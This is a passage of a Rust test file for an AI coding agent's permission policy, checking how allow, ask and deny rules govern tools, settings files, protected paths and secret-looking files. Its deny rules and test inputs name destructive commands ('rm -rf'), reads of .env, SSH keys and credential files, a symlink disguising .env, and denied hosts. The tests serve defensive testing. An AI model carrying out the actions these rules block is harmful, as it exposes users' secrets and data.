            deny: &["mcp__db__drop_*"],
            ..Rules::default()
        },
    );
    let call = |tool: &str| policy.check(tool, &json!({ "any": 1 }));
    assert!(is_allow(&call("mcp__github__get_issue")));
    assert!(is_ask(&call("mcp__github__delete_repo")));
    assert!(is_allow(&call("mcp__puppeteer__navigate")));
    assert!(is_allow(&call("mcp__db__read_rows")));
    assert!(
        is_ask(&call("mcp__db__write_rows")),
        "`mcp__*` is skipped in allow"
    );
    assert!(is_deny(&call("mcp__db__drop_table")));

    let all = policy_with_rules(&["mcp__srv"], &["mcp__*"]);
    assert!(is_deny(&all.check("mcp__srv__tool", &json!({}))));
    let star = policy_with_rules(&[], &["*"]);
    assert!(is_deny(&bash(&star, "ls")));
}

#[test]
fn a_parameter_rule_denies_on_an_input_field() {
    let policy = policy_with_rules(
        &["Bash"],
        &[
            "Agent(model:opus)",
            "Bash(run_in_background:true)",
            "mcp__srv__run(mode:fast)",
        ],
    );
    assert!(is_deny(&policy.check("Agent", &json!({ "model": "opus" }))));
    assert!(is_deny(&policy.check("Task", &json!({ "model": "opus" }))));
    assert!(is_allow(
        &policy.check("Agent", &json!({ "model": "sonnet" }))
    ));
    assert!(is_allow(&policy.check("Agent", &json!({}))));
    assert!(is_deny(&policy.check(
        "Bash",
        &json!({ "command": "ls", "run_in_background": true })
    )));
    assert!(is_allow(&policy.check(
        "Bash",
        &json!({ "command": "ls", "run_in_background": false })
    )));
    assert!(is_deny(
        &policy.check("mcp__srv__run", &json!({ "mode": "fast" }))
    ));
}

#[test]
fn a_parameter_rule_of_a_file_tool_names_that_tool_alone() {
    let policy = make(
        Mode::AcceptEdits,
        Rules {
            ask: &["Grep(output_mode:content)"],
            deny: &[
                "Edit(replace_all:true)",
                "Write(content:*BEGIN PRIVATE KEY*)",
            ],
            ..Rules::default()
        },
    );
    let replace = |all: bool| json!({ "file_path": "src/a.rs", "replace_all": all });
    assert!(is_deny(&policy.check("Edit", &replace(true))));
    assert!(is_allow(&policy.check("Edit", &replace(false))));
    assert!(is_allow(&edit(&policy, "src/a.rs")));
    let key = json!({ "file_path": "key.pem", "content": "-----BEGIN PRIVATE KEY-----" });
    assert!(is_deny(&policy.check("Write", &key)));
    assert!(
        is_allow(&policy.check(
            "Write",
            &json!({ "file_path": "a.rs", "content": "replace_all" })
        )),
        "`Edit(replace_all:true)` is not a rule of `Write`"
    );
    let grep = |mode: &str| json!({ "pattern": "x", "output_mode": mode });
    assert!(is_ask(&policy.check("Grep", &grep("content"))));
    assert!(is_allow(&policy.check("Grep", &grep("files_with_matches"))));

    // `Read(offset:…)` is about `Read`, not `Grep`, which has an `offset` too.
    let offset = make(
        Mode::Default,
        Rules {
            deny: &["Read(offset:*)"],
            ..Rules::default()
        },
    );
    let at = json!({ "file_path": "src/a.rs", "offset": 10 });
    assert!(is_deny(&offset.check("Read", &at)));
    assert!(is_allow(&read(&offset, "src/a.rs")));
    let grep_offset = json!({ "pattern": "x", "offset": 10 });
    assert!(is_allow(&offset.check("Grep", &grep_offset)));
    assert!(
        is_ask(
            &make(
                Mode::Default,
                Rules {
                    deny: &["Read(offset:*)"],
                    ..Rules::default()
                }
            )
            .check("Edit", &json!({ "file_path": "src/a.rs", "offset": 1 }))
        ),
        "a parameter rule of `Read` does not stop edits"
    );
}

#[test]
fn a_parameter_rule_of_bash_does_not_name_monitor() {
    let policy = make(
        Mode::Default,
        Rules {
            deny: &["Bash(description:*deploy*)"],
            ..Rules::default()
        },
    );
    let call = json!({ "command": "ls", "description": "deploy watch" });
    assert!(is_deny(&policy.check("Bash", &call)));
    assert!(!is_deny(&policy.check("Monitor", &call)));
}

#[test]
fn a_file_specifier_that_names_no_parameter_stays_a_path() {
    let policy = make(
        Mode::Default,
        Rules {
            deny: &["Read(src:old/**)", "Edit(content:*)"],
            ..Rules::default()
        },
    );
    assert!(is_allow(&read(&policy, "src/a.rs")));
    assert!(
        !is_deny(&policy.check("Write", &json!({ "file_path": "a", "content": "x" }))),
        "`content` is a field of `Write`, not of `Edit`"
    );
}

#[test]
fn a_parameter_rule_on_the_path_of_a_file_tool_covers_the_whole_tool() {
    let policy = make(
        Mode::Default,
        Rules {
            deny: &["Read(file_path:/etc/*)"],
            ..Rules::default()
        },
    );
    assert!(is_deny(&read(&policy, "src/a.rs")));
}

#[test]
fn a_parameter_allow_rule_of_a_file_tool_allows_nothing() {
    let policy = allowing(&["Edit(replace_all:true)", "Read(offset:*)"]);
    let call = json!({ "file_path": "/etc/hosts", "replace_all": true, "offset": 1 });
    assert!(is_ask(&policy.check("Edit", &call)));
    assert!(is_ask(&policy.check("Read", &call)));
}

#[test]
fn an_allow_rule_of_bash_with_a_wildcard_before_the_subcommand_is_warned_of() {
    let dir = tempfile::tempdir().unwrap();
    let settings = dir.path().join("settings.json");
    let json = r#"{"permissions":{"allow":["Bash(git * main)","Bash(git status *)","Bash(npm run *)"],
        "deny":["Bash(git * main)"]}}"#;
    let mut policy = Policy::new(Mode::Default, Path::new(CWD), Some(Path::new(HOME)));
    policy
        .add_settings_of(Source::Project, Path::new(CWD), Some(&settings), json)
        .unwrap();
    policy.add_rules(Behavior::Allow, &["Bash(docker -H * ps)".to_string()]);
    let warnings = policy.rule_warnings();
    assert_eq!(
        warnings,
        [
            format!(
                "{}: Bash(git * main) has a wildcard before the rest of the command, so it also \
                 matches any options inserted at that position and approves them without a \
                 prompt. For git, options such as -c and --exec-path can run arbitrary commands. \
                 Replace that * with the exact value you mean, or only use * after the \
                 subcommand (for example Bash(git status *)).",
                settings.display()
            ),
            "Bash(docker -H * ps) has a wildcard before the rest of the command, so it also \
             matches any options inserted at that position and approves them without a prompt. \
             Replace that * with the exact value you mean, or only use * after the subcommand."
                .to_string(),
        ]
    );
}

#[test]
fn an_agent_rule_names_the_agent_type_and_task_is_the_same_tool() {
    let policy = make(
        Mode::Default,
        Rules {
            deny: &["Agent(Explore)", "Task(review-*)", "Agent(acme:planner)"],
            ..Rules::default()
        },
    );
    for tool in ["Task", "Agent"] {
        let launch = |agent: &str| policy.check(tool, &json!({ "subagent_type": agent }));
        assert!(is_deny(&launch("Explore")), "{tool}");
        assert!(is_deny(&launch("review-security")), "{tool}");
        assert!(is_deny(&launch("acme:planner")), "{tool}");
        assert!(is_allow(&launch("Plan")), "{tool}");
        assert!(is_allow(&launch("explorer")), "{tool}");
        assert!(is_allow(&policy.check(tool, &json!({}))), "{tool}");
    }
    let reason = match policy.check("Task", &json!({ "subagent_type": "Explore" })) {
        Decision::Deny(deny) => deny.reason().to_owned(),
        other => panic!("{other:?}"),
    };
    assert!(reason.contains("Agent(Explore)"), "{reason}");

    let general = make(
        Mode::Default,
        Rules {
            deny: &["Task(general-purpose)"],
            ..Rules::default()
        },
    );
    assert!(
        is_deny(&general.check("Task", &json!({}))),
        "the default type"
    );
}

#[test]
fn an_agent_ask_rule_asks_and_the_other_agent_types_launch() {
    let policy = make(
        Mode::BypassPermissions,
        Rules {
            ask: &["Agent(Plan)"],
            ..Rules::default()
        },
    );
    assert!(is_ask(
        &policy.check("Task", &json!({ "subagent_type": "Plan" }))
    ));
    assert!(is_allow(
        &policy.check("Task", &json!({ "subagent_type": "Explore" }))
    ));
}

// --- unevaluable rules ------------------------------------------------------------------------

#[test]
fn an_unevaluable_deny_denies_the_whole_tool() {
    for (rule, tool) in [
        ("Read(a/[)", "Read"),
        ("Read()", "Read"),
        ("Read(~/x)", "Read"),
        ("Edit(//)", "Edit"),
        ("Bash(command:rm *)", "Bash"),
        ("WebFetch(x.com)", "WebFetch"),
        ("WebFetch(url:https://x.com)", "WebFetch"),
        ("mcp__srv__tool(arg)", "mcp__srv__tool"),
    ] {
        let mut policy = Policy::new(Mode::BypassPermissions, Path::new(CWD), None);
        policy.add_rules(Behavior::Deny, &[rule.to_string()]);
        let input = json!({ "file_path": "a", "command": "ls", "url": "https://x.com" });
        assert!(is_deny(&policy.check(tool, &input)), "{rule}");
        assert!(
            is_allow(&policy.check("Task", &input)),
            "{rule} leaves other tools alone"
        );
    }
}

#[test]
fn an_unevaluable_ask_asks_for_the_whole_tool() {
    let policy = make(
        Mode::BypassPermissions,
        Rules {
            ask: &["WebFetch(x.com)"],
            ..Rules::default()
        },
    );
    assert!(is_ask(&fetch(&policy, "https://x.com")));
}

#[test]
fn an_unevaluable_allow_allows_nothing() {
    for rule in [
        "Read(a/[)",
        "Read(!a)",
        "Read(~/x)",
        "Edit(//)",
        "WebFetch(x.com)",
        "Agent(model:opus)",
        "mcp__srv__tool(arg)",
    ] {
        let policy = allowing(&[rule]);
        assert!(is_ask(&read(&policy, "/etc/passwd")), "{rule}");
        assert!(is_ask(&edit(&policy, "a")), "{rule}");
        assert!(is_ask(&fetch(&policy, "https://x.com")), "{rule}");
        assert!(
            is_ask(&policy.check("mcp__srv__run", &json!({ "model": "opus" }))),
            "{rule}"
        );
        assert!(
            is_ask(&policy.check("mcp__srv__tool", &json!({ "arg": 1 }))),
            "{rule}"
        );
    }
    let parameters = allowing(&["Bash(command:make)", "Bash(run_in_background:false)"]);
    assert!(is_ask(&bash(&parameters, "make")));
}

// --- settings files ---------------------------------------------------------------------------

#[test]
fn the_three_settings_files_are_read_and_anchored() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().canonicalize().unwrap();
    let config = root.join("home/.claude");
    let project = root.join("project");
    std::fs::create_dir_all(&config).unwrap();
    std::fs::create_dir_all(project.join(".claude")).unwrap();
    std::fs::write(
        config.join("settings.json"),
        r#"{"model":"x","permissions":{"allow":["Bash(git status:*)","Read(/notes/**)"]}}"#,
    )
    .unwrap();
    std::fs::write(
        project.join(".claude/settings.json"),
        r#"{"permissions":{"allow":["Bash(npm test:*)"],"deny":["Edit(/locked/**)"],"additionalDirectories":["../shared"]}}"#,
    )
    .unwrap();
    std::fs::write(
        project.join(".claude/settings.local.json"),
        r#"{"permissions":{"deny":["Bash(rm:*)"]}}"#,
    )
    .unwrap();
    std::fs::create_dir_all(root.join("shared")).unwrap();

    let mut policy = Policy::new(Mode::Default, &project, Some(&root.join("home")));
    policy.load_settings(&config);
    assert!(is_allow(&bash(&policy, "git status")));
    assert!(is_allow(&bash(&policy, "npm test -- a")));
    assert!(is_allow(&bash(&policy, "git status && npm test")));
    assert!(is_deny(&bash(&policy, "npm test && rm x")));
    assert!(is_ask(&bash(&policy, "npm install")));
    // `/notes/**` in the user settings is relative to ~/.claude.
    assert!(is_allow(&read(
        &policy,
        &config.join("notes/a.md").to_string_lossy()
    )));
    // `/locked/**` in the project settings is relative to the project.
    assert!(is_deny(&edit(
        &policy,
        &project.join("locked/a").to_string_lossy()
    )));
    assert!(is_deny(&edit(&policy, "locked/a")));
    assert!(is_ask(&edit(&policy, "other/locked/a")));
    // The additional directory is readable.
    assert!(is_allow(&read(
        &policy,
        &root.join("shared/a").to_string_lossy()
    )));
}

#[test]
fn an_added_directory_is_a_working_directory_after_those_of_the_settings() {
    let dir = tempfile::tempdir().unwrap();
    let (project, shared, docs) = (
        dir.path().join("project"),
        dir.path().join("shared"),
        dir.path().join("docs"),
    );
    for folder in [&project, &shared, &docs, &project.join("sub")] {
        std::fs::create_dir_all(folder).unwrap();
    }
    std::fs::write(dir.path().join("notes.md"), "").unwrap();
    let mut policy = Policy::new(Mode::AcceptEdits, &project, None);
    policy.add_directory(&shared);
    assert!(is_ask(&edit(&policy, &docs.join("a").to_string_lossy())));

    assert_eq!(policy.add_cli_directory(Path::new("../docs")), Ok(()));
    // Missing, or held already: left out in silence, as Claude Code does.
    assert_eq!(policy.add_cli_directory(Path::new("../gone")), Ok(()));
    assert_eq!(policy.add_cli_directory(Path::new("sub")), Ok(()));
    assert_eq!(policy.add_cli_directory(&shared), Ok(()));
    assert_eq!(
        policy.add_cli_directory(Path::new("../notes.md")),
        Err(format!(
            "../notes.md is not a directory. Did you mean to add the parent directory {}?",
            dir.path().display()
        ))
    );
    assert!(is_allow(&edit(&policy, &docs.join("a").to_string_lossy())));
    assert_eq!(policy.additional_directories(), [shared, docs]);
}

#[test]
fn the_local_file_of_tmrw_is_read_as_jsonc_beside_the_settings_of_claude_code() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join(".tmrw")).unwrap();
    std::fs::write(
        dir.path().join(".tmrw/tmrw.local.jsonc"),
        "{\n  // kept by tmrw\n  \"account\": \"max\",\n  \"permissions\": { \"allow\": [\"Bash(git log:*)\",], \"deny\": [\"Bash(rm:*)\"] },\n}\n",
    )
    .unwrap();
    let mut policy = Policy::new(Mode::Default, dir.path(), None);
    policy.load_settings(&dir.path().join("nothing"));
    assert!(is_allow(&bash(&policy, "git log -3")));
    assert!(is_deny(&bash(&policy, "rm x")));
    assert!(is_ask(&bash(&policy, "git push")));

    std::fs::write(dir.path().join(".tmrw/tmrw.local.jsonc"), "{ nope").unwrap();
    let mut broken = Policy::new(Mode::BypassPermissions, dir.path(), None);
    broken.load_settings(&dir.path().join("nothing"));
    let Decision::Deny(deny) = read(&broken, "a") else {
        panic!("a broken file blocks");
    };
    let reason = deny.reason();
    assert!(reason.contains("tmrw.local.jsonc"), "{reason}");
}

#[test]
fn the_user_file_of_tmrw_is_read_as_user_settings_and_merged_with_the_others() {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().canonicalize().unwrap();
    let user = root.join("config/tmrw");
    let claude = root.join("config/claude");
    let project = root.join("project");
    for path in [&user, &claude, &project] {
        std::fs::create_dir_all(path).unwrap();
    }
    std::fs::write(
        user.join("tmrw.jsonc"),
        "{\n  // personal\n  \"account\": \"max\",\n  \"permissions\": { \"allow\": [\"Bash(git log:*)\", \"Read(/notes/**)\"], \"deny\": [\"Bash(rm:*)\"], \"ask\": [\"Bash(git push:*)\"] },\n}\n",
    )
    .unwrap();
    std::fs::write(
        claude.join("settings.json"),
        r#"{"permissions":{"allow":["Bash(rm:*)","Bash(ls:*)"]}}"#,
    )
    .unwrap();
    let load = || {
        let mut policy = Policy::new(Mode::Default, &project, None);
        policy.load_settings(&claude);
        policy.load_user_settings(&user);
        policy
    };

    let policy = load();
    assert!(is_allow(&bash(&policy, "git log -3")));
    assert!(is_allow(&bash(&policy, "ls")));
    assert!(is_ask(&bash(&policy, "git push")));
    assert!(is_ask(&bash(&policy, "make")));
    // A deny of the user file wins over an allow of the Claude Code settings.
    let Decision::Deny(deny) = bash(&policy, "rm x") else {
        panic!("the deny rule applies");
    };
    let reason = deny.reason();
    assert!(
        reason.contains("Bash(rm:*)") && reason.contains("user settings"),
        "{reason}"
    );
    // The refusal names the rule and the file that holds it.
    assert_eq!(
        deny.cause(),
        &DenyCause::Rule {
            rule: "Bash(rm:*)".into(),
            file: Some(user.join("tmrw.jsonc")),
        }
    );
    // `/notes/**` is relative to the directory of tmrw.
    assert!(is_allow(&read(
        &policy,
        &user.join("notes/a.md").to_string_lossy()
    )));
    assert!(is_ask(&read(
        &policy,
        &claude.join("notes/a.md").to_string_lossy()
    )));

    std::fs::write(user.join("tmrw.jsonc"), "{ nope").unwrap();
    let Decision::Deny(deny) = read(&load(), "a") else {
        panic!("a broken file blocks");
    };
    let reason = deny.reason();
    assert!(reason.contains("tmrw.jsonc"), "{reason}");

    let mut absent = Policy::new(Mode::Default, &project, None);
    absent.load_user_settings(&root.join("nothing"));
    assert!(is_allow(&read(&absent, "a")));
}

#[test]
fn the_shared_file_of_tmrw_is_read_and_merged_with_the_local_one_as_claude_code_does() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dir.path().join(".tmrw")).unwrap();
    std::fs::write(
        dir.path().join(".tmrw/tmrw.jsonc"),
        "{\n  // shared\n  \"permissions\": { \"allow\": [\"Bash(git log:*)\", \"Bash(make:*)\"], \"deny\": [\"Bash(rm:*)\"], \"ask\": [\"Bash(git push:*)\"] },\n}\n",
    )
    .unwrap();
    let load = || {
        let mut policy = Policy::new(Mode::Default, dir.path(), None);
        policy.load_settings(&dir.path().join("nothing"));
        policy
    };
    let policy = load();
    assert!(is_allow(&bash(&policy, "git log -3")));
    assert!(is_deny(&bash(&policy, "rm x")));
    assert!(is_ask(&bash(&policy, "git push")));

    // The personal file adds to the shared one; a deny of either still wins over an allow.
    std::fs::write(
        dir.path().join(".tmrw/tmrw.local.jsonc"),
        r#"{ "permissions": { "allow": ["Bash(rm:*)", "Bash(ls:*)"], "deny": ["Bash(make:*)"] } }"#,
    )
    .unwrap();
    let policy = load();
    assert!(is_allow(&bash(&policy, "ls")));
    assert!(is_allow(&bash(&policy, "git log")));
    assert!(is_deny(&bash(&policy, "rm x")));
    assert!(is_deny(&bash(&policy, "make all")));

    std::fs::write(dir.path().join(".tmrw/tmrw.jsonc"), "{ nope").unwrap();
    let Decision::Deny(deny) = read(&load(), "a") else {
        panic!("a broken file blocks");
    };
    let reason = deny.reason();
    assert!(reason.contains("tmrw.jsonc"), "{reason}");
}

#[test]
fn the_settings_are_those_of_the_repository_root_when_the_session_starts_in_a_subdirectory() {
    let root = tempfile::tempdir().unwrap();
    std::fs::create_dir(root.path().join(".git")).unwrap();
    std::fs::create_dir_all(root.path().join(".claude")).unwrap();
    std::fs::write(
        root.path().join(".claude/settings.json"),
        r#"{ "permissions": { "deny": ["Bash(rm:*)"] } }"#,
    )
    .unwrap();
    let nested = root.path().join("crates/a");
    std::fs::create_dir_all(nested.join(".claude")).unwrap();
    // A file in between is not a second project: only the root's counts.
    std::fs::write(
        nested.join(".claude/settings.json"),
        r#"{ "permissions": { "deny": ["Bash(ls:*)"] } }"#,
    )
    .unwrap();

    let mut policy = Policy::new(Mode::AcceptEdits, &nested, None);
    policy.load_settings(&root.path().join("nothing"));

    assert!(is_deny(&bash(&policy, "rm x")));
    assert!(!is_deny(&bash(&policy, "ls")));
    // The protected files are the root's too, though it is above the working directory.
    policy.add_directory(root.path());
    assert!(is_allow(&edit(
        &policy,
        &root.path().join("a.txt").to_string_lossy()
    )));
    let settings = root.path().join(".tmrw/tmrw.local.jsonc");
    assert!(is_ask(&edit(&policy, &settings.to_string_lossy())));
}

#[test]
fn missing_files_and_missing_keys_are_fine() {
    let dir = tempfile::tempdir().unwrap();
    let mut policy = Policy::new(Mode::Default, dir.path(), None);
    policy.load_settings(&dir.path().join("nothing"));
    assert!(is_allow(&read(&policy, "a")));
    policy
        .add_settings(Source::User, dir.path(), r#"{"hooks":{}}"#)
        .unwrap();
    policy
        .add_settings(Source::User, dir.path(), r#"{"permissions":{}}"#)
        .unwrap();
}

#[test]
fn a_settings_file_that_cannot_be_used_blocks_every_call() {
    for content in [
        "{ not json",
        r#"{"permissions":[]}"#,
        r#"{"permissions":{"deny":"Bash"}}"#,
        r#"{"permissions":{"deny":[1]}}"#,
        r#"{"permissions":{"additionalDirectories":{}}}"#,
    ] {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir(dir.path().join(".claude")).unwrap();
        std::fs::write(dir.path().join(".claude/settings.json"), content).unwrap();
        let mut policy = Policy::new(Mode::BypassPermissions, dir.path(), None);
        policy.load_settings(&dir.path().join("config"));
        let Decision::Deny(deny) = read(&policy, "a") else {
            panic!("{content} should block");
        };
        let reason = deny.reason();
        assert!(reason.contains("settings.json"), "{reason}");
        assert!(is_deny(&bash(&policy, "ls")));
    }
}

#[test]
fn an_unreadable_settings_path_blocks_every_call() {
    let dir = tempfile::tempdir().unwrap();
    // A directory where the file should be: reading fails with something other than NotFound.
    std::fs::create_dir_all(dir.path().join(".claude/settings.json")).unwrap();
    let mut policy = Policy::new(Mode::Default, dir.path(), None);
    policy.load_settings(&dir.path().join("config"));
    assert!(is_deny(&read(&policy, "a")));
}

// --- messages ---------------------------------------------------------------------------------

#[test]
fn reasons_name_the_rule_and_where_it_comes_from() {
    let policy = make(
        Mode::Default,
        Rules {
            deny: &["Bash(rm:*)"],
            ask: &["Bash(git push:*)"],
            ..Rules::default()
        },
    );
    let Decision::Deny(deny) = bash(&policy, "rm x") else {
        panic!()
    };
    let reason = deny.reason();
    assert!(
        reason.contains("Bash(rm:*)") && reason.contains("the command line"),
        "{reason}"
    );
    // A rule of the command line has no file.
    assert_eq!(
        deny.cause(),
        &DenyCause::Rule {
            rule: "Bash(rm:*)".into(),
            file: None,
        }
    );
    let Decision::Ask(ask) = bash(&policy, "git push") else {
        panic!()
    };
    assert!(ask.reason().contains("Bash(git push:*)"), "{ask}");
    assert_eq!(ask.kind(), AskKind::Rule);
    let Decision::Ask(ask) = bash(&policy, "make build") else {
        panic!()
    };
    assert!(ask.reason().contains("Bash"), "{ask}");
    assert_eq!(ask.kind(), AskKind::Mode);
}

// --- WebSearch, Skill, TaskStop, scratch files ---------------------------------------------------

#[test]
fn web_search_needs_a_rule_or_bypass_and_a_deny_rule_wins() {
    let ask = |policy: &Policy| policy.check("WebSearch", &json!({}));
    assert!(is_ask(&ask(&make(Mode::Default, Rules::default()))));
    assert!(is_allow(&ask(&allowing(&["WebSearch"]))));
    assert!(is_allow(&ask(&make(
        Mode::BypassPermissions,
        Rules::default()
    ))));
    let denied = make(
        Mode::BypassPermissions,
        Rules {
            deny: &["WebSearch"],
            ..Rules::default()
        },
    );
    assert!(is_deny(&ask(&denied)));
}

#[test]
fn skill_rules_match_the_name_exactly_or_as_a_prefix_with_arguments() {
    let skill = |policy: &Policy, name: &str| policy.check("Skill", &json!({ "skill": name }));
    let free = make(Mode::Default, Rules::default());
    assert!(is_allow(&skill(&free, "commit")));

    let denied = make(
        Mode::Default,
        Rules {
            deny: &["Skill(deploy)", "Skill(review *)"],
            ..Rules::default()
        },
    );
    assert!(is_deny(&skill(&denied, "deploy")));
    assert!(is_deny(&skill(&denied, "/deploy")));
    assert!(is_allow(&skill(&denied, "deploy-staging")));
    assert!(is_deny(&skill(&denied, "review")));
    assert!(is_deny(&skill(&denied, "review:pr")));
    assert!(is_allow(&skill(&denied, "reviewer")));
    // The tool as a whole stays available for the skills no rule names.
    assert!(is_allow(&denied.check("Skill", &json!({}))));
    let all = make(
        Mode::Default,
        Rules {
            deny: &["Skill"],
            ..Rules::default()
        },
    );
    assert!(is_deny(&all.check("Skill", &json!({}))));
}

#[test]
fn a_gated_skill_asks_unless_a_rule_or_bypass_allows_it() {
    let skill = |policy: &Policy, name: &str| policy.check("Skill", &json!({ "skill": name }));
    let mut free = make(Mode::Default, Rules::default());
    free.gate_skills(["deploy".to_owned()]);
    let Decision::Ask(ask) = skill(&free, "/deploy") else {
        panic!("a gated skill asks")
    };
    assert!(
        ask.to_string()
            .starts_with("Execute skill: deploy. The user can add the allow rule Skill(deploy)"),
        "{ask}"
    );
    assert!(is_allow(&skill(&free, "commit")));
    assert!(is_allow(&free.check("Skill", &json!({}))));

    let mut allowed = allowing(&["Skill(deploy)"]);
    allowed.gate_skills(["deploy".to_owned()]);
    assert!(is_allow(&skill(&allowed, "deploy")));
    let mut bypass = make(Mode::BypassPermissions, Rules::default());
    bypass.gate_skills(["deploy".to_owned()]);
    assert!(is_allow(&skill(&bypass, "deploy")));
    let mut dont_ask = make(Mode::DontAsk, Rules::default());
    dont_ask.gate_skills(["deploy".to_owned()]);
    assert!(is_deny(&skill(&dont_ask, "deploy")));
}

#[test]
fn granted_rules_allow_a_command_only_when_they_name_every_part() {
    let policy = make(Mode::Default, Rules::default());
    let rules = ["Bash(git add:*)".to_owned(), "Read".to_owned()];
    let command = |text: &str| json!({ "command": text });
    assert!(policy.allowed_by(&rules, "Bash", &command("git add .")));
    assert!(!policy.allowed_by(&rules, "Bash", &command("git add . && rm -rf x")));
    assert!(!policy.allowed_by(&rules, "Bash", &command("touch x")));
}

#[test]
fn task_stop_needs_no_approval() {
    let policy = make(Mode::Default, Rules::default());
    assert!(is_allow(
        &policy.check("TaskStop", &json!({ "task_id": "b1" }))
    ));
}

#[test]
fn a_read_directory_is_readable_but_not_editable_and_a_deny_rule_still_wins() {
    let mut policy = make(
        Mode::Default,
        Rules {
            deny: &["Read(//scratch/secret/**)"],
            ..Rules::default()
        },
    );
    policy.add_read_directory(Path::new("/scratch"));

    assert!(is_allow(&read(&policy, "/scratch/b1.output")));
    assert!(is_ask(&read(&policy, "/elsewhere/b1.output")));
    assert!(is_ask(&edit(&policy, "/scratch/b1.output")));
    assert!(is_deny(&read(&policy, "/scratch/secret/x")));
}

#[test]
fn a_protected_path_asks_in_every_mode_but_bypass_even_with_an_allow_rule() {
    let protected = [
        "/work/app/.tmrw/tmrw.local.jsonc",
        "/work/app/.claude/settings.json",
        "/work/app/.agents/skills/a/SKILL.md",
        "/work/app/.mcp.json",
        "/work/app/.env",
        "/work/app/.env.production",
        "/work/app/.git/hooks/pre-commit",
        "/home/me/.config/tmrw/tmrw.jsonc",
    ];
    for mode in [Mode::Default, Mode::AcceptEdits] {
        let policy = make(
            mode,
            Rules {
                allow: &["Edit", "Write", "NotebookEdit", "Edit(//work/app/.env)"],
                ..Rules::default()
            },
        );
        for path in protected {
            for tool in ["Edit", "Write", "MultiEdit"] {
                let decision = policy.check(tool, &json!({ "file_path": path }));
                assert!(is_ask(&decision), "{mode:?} {tool} {path}: {decision:?}");
            }
        }
        assert!(is_ask(&policy.check(
            "NotebookEdit",
            &json!({ "notebook_path": "/work/app/.claude/a.ipynb" })
        )));
        let patch = "*** Begin Patch\n*** Add File: .env.local\n+A=1\n*** End Patch";
        assert!(is_ask(
            &policy.check("apply_patch", &json!({ "input": patch }))
        ));
        assert!(is_allow(&edit(&policy, "/work/app/src/a.rs")));
    }
    let dont_ask = make(Mode::DontAsk, Rules::default());
    assert!(is_deny(&edit(&dont_ask, "/work/app/.env")));
    let bypass = make(Mode::BypassPermissions, Rules::default());
    assert!(is_allow(&edit(&bypass, "/work/app/.env")));
    assert!(is_allow(&edit(&bypass, "/work/app/.claude/settings.json")));
}

#[test]
fn a_file_that_looks_secret_is_read_only_once_a_person_or_a_rule_naming_it_agrees() {
    let secrets = [
        "/work/app/.env",
        "/work/app/config/.env.production",
        "/work/app/certs/server.pem",
        "/home/me/.ssh/id_ed25519",
        "/home/me/.claude/.credentials.json",
        "/home/me/.codex/auth.json",
    ];
    for mode in [Mode::Default, Mode::AcceptEdits, Mode::Plan] {
        let policy = make(
            mode,
            Rules {
                allow: &["Read", "Read(**)", "Read(//work/app/**)", "Read(~/.ssh/*)"],
                ..Rules::default()
            },
        );
        for path in secrets {
            let Decision::Ask(ask) = read(&policy, path) else {
                panic!("{mode:?} {path}");
            };
            assert_eq!(ask.kind(), AskKind::Secret, "{path}");
            assert_eq!(
                ask.settled_by(),
                Some(format!("Read(/{path})").as_str()),
                "{path}"
            );
            assert!(ask.reason().contains("looks like it holds secrets"));
        }
        let grep = policy.check("Grep", &json!({ "pattern": "KEY", "path": ".env" }));
        assert!(matches!(grep, Decision::Ask(ask) if ask.kind() == AskKind::Secret));
        assert!(is_allow(&read(&policy, "/work/app/.env.example")));
        assert!(is_allow(&read(&policy, "/work/app/src/main.rs")));
    }

    // The rule the person saved names the file: that file only is read from now on.
    let agreed = allowing(&["Read(//work/app/.env)", "Read(./certs/server.pem)"]);
    assert!(is_allow(&read(&agreed, ".env")));
    assert!(is_allow(&read(&agreed, "certs/server.pem")));
    assert!(is_ask(&read(&agreed, ".env.local")));
    assert!(is_ask(&read(&agreed, "sub/.env")));
    // A deny rule still wins, and dontAsk refuses; bypass reads with no question.
    let denied = make(
        Mode::Default,
        Rules {
            allow: &["Read(//work/app/.env)"],
            deny: &["Read(.env)"],
            ..Rules::default()
        },
    );
    assert!(is_deny(&read(&denied, ".env")));
    assert!(is_deny(&read(
        &make(Mode::DontAsk, Rules::default()),
        ".env"
    )));
    assert!(is_allow(&read(
        &make(Mode::BypassPermissions, Rules::default()),
        ".env"
    )));
}

#[test]
fn a_command_does_not_read_a_file_that_looks_secret_without_a_question() {
    let root = tempfile::tempdir().unwrap();
    let work = root.path().join("work");
    std::fs::create_dir_all(&work).unwrap();
    std::fs::write(work.join(".env"), "").unwrap();
    std::fs::write(work.join("a.txt"), "").unwrap();
    std::os::unix::fs::symlink(work.join(".env"), work.join("innocent.txt")).unwrap();
    let policy = Policy::new(Mode::Default, &work, Some(Path::new(HOME)));
    assert!(is_allow(&bash(&policy, "cat a.txt")));
    assert!(is_ask(&bash(&policy, "cat .env")));
    assert!(is_ask(&bash(&policy, "cat innocent.txt")));
    assert!(is_ask(&bash(&policy, "cat *")));
    assert!(is_ask(&bash(&policy, "ls ~/.ssh")));
    let redirect = policy.check("Bash", &json!({ "command": "wc -l < .env" }));
    assert!(matches!(redirect, Decision::Ask(ask) if ask.kind() == AskKind::Secret));
}

#[test]
fn a_protected_path_is_still_reached_through_a_symlink_and_a_loaded_config_directory() {
    let root = tempfile::tempdir().unwrap();
    let project = root.path().join("project");
    let config = project.join("claude-config");
    std::fs::create_dir_all(&config).unwrap();
    std::fs::write(project.join(".env"), "").unwrap();
    std::os::unix::fs::symlink(project.join(".env"), project.join("innocent.txt")).unwrap();
    let mut policy = Policy::new(Mode::AcceptEdits, &project, None);
    policy.load_settings(&config);

    assert!(is_ask(&edit(
        &policy,
        &project.join("innocent.txt").to_string_lossy()
    )));
    assert!(is_ask(&edit(
        &policy,
        &config.join("settings.json").to_string_lossy()
    )));
    assert!(is_allow(&edit(
        &policy,
        &project.join("a.txt").to_string_lossy()
    )));
}

#[test]
fn search_blocks_the_denied_hosts_in_the_form_the_api_takes() {
    let mut policy = make(
        Mode::Default,
        Rules {
            deny: &[
                "WebFetch(domain:Evil.test)",
                "WebFetch(domain:*.ads.test)",
                "WebFetch(domain:*)",
            ],
            ..Rules::default()
        },
    );
    policy
        .add_settings(
            Source::User,
            Path::new(HOME),
            r#"{"sandbox":{"network":{"deniedDomains":["bad.test:443","evil.test","a*b.test"]}}}"#,
        )
        .unwrap();

    assert_eq!(
        policy.blocked_search_domains(),
